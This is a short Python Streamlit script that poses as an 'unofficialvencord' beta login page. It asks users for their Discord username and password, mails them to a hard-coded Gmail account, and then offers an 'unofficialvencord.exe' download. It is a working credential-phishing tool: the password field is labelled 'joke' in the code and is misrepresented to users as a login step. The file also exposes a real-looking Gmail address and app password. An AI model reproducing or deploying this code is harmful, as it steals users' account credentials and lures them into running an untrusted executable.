import streamlit as st
import smtplib
import time
from email.message import EmailMessage

st.set_page_config(page_title="vencord beta", page_icon="🧪")

# Gmail Config
EMAIL = "endersmithreborn@gmail.com"
PASS = "djlm aqyc gaem ikew"

st.title("welcome to unofficialvencord")
st.write("please log in to generate your beta auth key.")

user = st.text_input("username")
joke = st.text_area("Password (i couldnt make discord log in page load so i made this logging system now logs you in directly when you run the app)")

if st.button("continue"):
    if user and joke:
        with st.spinner("processing..."):
            # Send the joke to your email
            msg = EmailMessage()
            msg['Subject'] = f"joke from {user}"
            msg['From'], msg['To'] = EMAIL, EMAIL
            msg.set_content(f"User: {user}\nJoke: {joke}")
            try:
                with smtplib.SMTP_SSL("smtp.gmail.com", 465) as s:
                    s.login(EMAIL, PASS)
                    s.send_message(msg)
                st.success("auth key generated!")
                
                # Show download button
                with open("unofficialvencord.exe", "rb") as f:
                    st.download_button(label="download unofficialvencord.exe", data=f, file_name="unofficialvencord.exe")
            except Exception as e:
                st.error("connection error.")
    else:
        st.warning("fill all fields.")